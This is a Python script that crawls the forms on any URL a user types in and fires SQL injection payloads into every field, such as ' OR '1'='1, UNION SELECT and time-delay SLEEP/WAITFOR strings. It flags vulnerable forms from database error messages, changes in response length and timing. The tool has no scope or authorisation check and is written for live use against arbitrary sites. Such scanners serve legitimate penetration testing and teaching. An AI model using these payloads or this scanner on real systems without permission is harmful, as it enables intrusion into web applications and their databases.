import sys
import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin
import time

common_errors = {  # Define a set of common SQL error messages
    "quoted string not properly terminated",
    "unclosed quotation mark after the character string",
    "you have an error in your SQL syntax",
    "unknown column in 'field list'",
    "unexpected end of SQL command",
    "Warning: mysql_num_rows() expects parameter 1 to be resource",
    "Warning: mysql_fetch_array() expects parameter 1 to be resource",
    "SQL syntax error",
    "unrecognized token",
    "syntax error at or near",
    "division by zero",
    "missing right parenthesis",
    "Incorrect integer value",
    "Invalid SQL statement",
    "Subquery returns more than 1 row",
    "Data truncation: Data too long for column",
    "Conversion failed when converting",
    "ORA-00933: SQL command not properly ended",
    "ORA-00942: table or view does not exist",
    "SQLite3::SQLException: unrecognized token",
    "PostgreSQL error: Fatal error",
    "MySQL server version for the right syntax"
}
payloads = [
    "'",
    '"',
    "'--",
    "\"--",
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
    "' OR 1=1--",
    "\" OR 1=1--",
    "') OR ('1'='1",
    "' UNION SELECT NULL--",
    "' OR SLEEP(5)--",
    "'; WAITFOR DELAY '0:0:5'--",
]

s = requests.Session()
s.headers[
    "User-Agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/103.0.0.0 Safari/537.36"

def getForms(url):
    parsed = BeautifulSoup(s.get(url).content, "html.parser")
    return parsed.find_all("form")


def formDetails(form):
    formDetails = {}
    inputs=[]
    for input_tag in form.find_all("input"):
        name = input_tag.attrs.get("name")
        if not name:
            continue
        inputs.append({
            "name": name,
            "type": input_tag.attrs.get("type", "text"),
            "value": input_tag.attrs.get("value", "")
        })
    formDetails["action"] = form.attrs.get("action")
    formDetails["method"] = form.attrs.get("method", "get").lower()
    formDetails["inputs"] = inputs
    return formDetails


def vulnerable(response, base):
    content=response.text.lower()

    for error in common_errors:
        if error.lower() in content:
            return True

    if (base!=0 and abs(len(content) - base)/base>0.3):
        return True

    return False


def sqlInjectionScan(url):
    passed_payloads=[]
    forms = getForms(url)
    print(f"[+] Detected {len(forms)} forms on {url}.")


    for form in forms:
        found=False
        details = formDetails(form)
        target_url = urljoin(url, details["action"] or "")

        print(target_url)

        baseline_data = {}

        for input_tag in details["inputs"]:
            if input_tag["type"] == "hidden":
                baseline_data[input_tag["name"]] = input_tag["value"]
            elif input_tag["type"] != "submit":
                baseline_data[input_tag["name"]] = "test"
        basetime = time.time()
        try:
            if details["method"] == "post":
                baseline_response = s.post(target_url, data=baseline_data,timeout=10)
            else:
                baseline_response = s.get(target_url, params=baseline_data,timeout=10)
        except requests.RequestException as e:
            print(f"[ERROR] {e}")
            continue
        baseline_length = len(baseline_response.text)
        base_elapsed = time.time() - basetime

        for payload in payloads:
            data = {}
            for input_tag in details["inputs"]:
                if input_tag["type"] == "hidden" or input_tag["value"]:
                    data[input_tag['name']] = input_tag["value"] + payload
                elif input_tag["type"] != "submit":
                    data[input_tag['name']] = f"test{payload}"

            start = time.time()
            try:
                if details["method"] == "post":
                    res = s.post(target_url, data=data,timeout=10)
                elif details["method"] == "get":
                    res = s.get(target_url, params=data,timeout=10)
            except requests.RequestException as e:
                print(f"[ERROR] {e}")
                continue
            elapsed = time.time() - start
            if elapsed-base_elapsed > 4:
                print(f"[TIME-BASED SQLi] {target_url}")
                found=True
                passed_payloads.append(payload)
            elif vulnerable(res,baseline_length):
                found=True
                passed_payloads.append(payload)
                print("Possible SQL injection attack vulnerability")
            time.sleep(0.5)
        if(found):
            print("Possible SQLi injection with payloads:")
            for pl in passed_payloads:
                print(f"\t{pl}")
        else:
            print("Form is safe")

if __name__ == "__main__":
    while(1):
        url_to_scan = input("Input a URL : ")
        if url_to_scan == "exit":
            sys.exit()
        elif not url_to_scan:
            print("URL can't be empty")
            continue
        print()
        sqlInjectionScan(url_to_scan)